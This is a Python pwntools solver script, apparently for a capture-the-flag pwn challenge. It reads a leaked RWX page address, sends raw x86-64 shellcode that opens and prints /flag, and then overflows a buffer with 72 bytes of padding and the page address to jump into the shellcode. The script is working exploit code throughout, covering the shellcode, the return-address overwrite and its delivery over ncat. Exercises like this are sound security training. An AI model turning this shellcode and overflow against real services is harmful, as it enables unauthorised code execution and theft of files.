#!/usr/bin/env python3
"""Solver (pwntools): shellcode into the RWX mmap page, overflow returns to it.

Usage:
    python3 solve.py <instance-host>     # production, via ncat --ssl :9305
    python3 solve.py --local [port]      # local testing against 127.0.0.1

Protocol (server side):
  1. server prints the leaked mmap shellcode page address
  2. client sends uint32 length, then that many shellcode bytes
  3. client sends the overflow: 72 bytes padding + page address
     (the read is capped at 80 bytes, exactly through the return addr)
Shellcode: open("/flag"), sendfile(1, fd, 0, 0x3e8), exit(0).
"""
import re
import sys

from pwn import *

context.log_level = 'error'

shellcode = bytes.fromhex(
    'bb666c616748c1e308b32f534831c0b0024889e74831f60f054831ff48ffc74889c6'
    '4831d24d31d2664181c2e8034831c0b0280f054831c0b03c0f05')


def connect(args):
    if args and args[0] == '--local':
        port = int(args[1]) if len(args) > 1 else 1337
        return remote('127.0.0.1', port)
    return process(['ncat', '--ssl', args[0], '9305'])


def main():
    p = connect(sys.argv[1:])
    out = p.recvuntil(b'shellcode length: ')
    page = int(re.search(rb'0x[0-9a-f]+', out).group(), 16)
    p.send(p32(len(shellcode)))
    p.recvuntil(b'shellcode: ')
    p.send(shellcode)
    p.recvuntil(b'data: ')
    p.send(b'A' * 72 + p64(page))
    print(p.recvall().decode(errors='replace'))


if __name__ == '__main__':
    main()
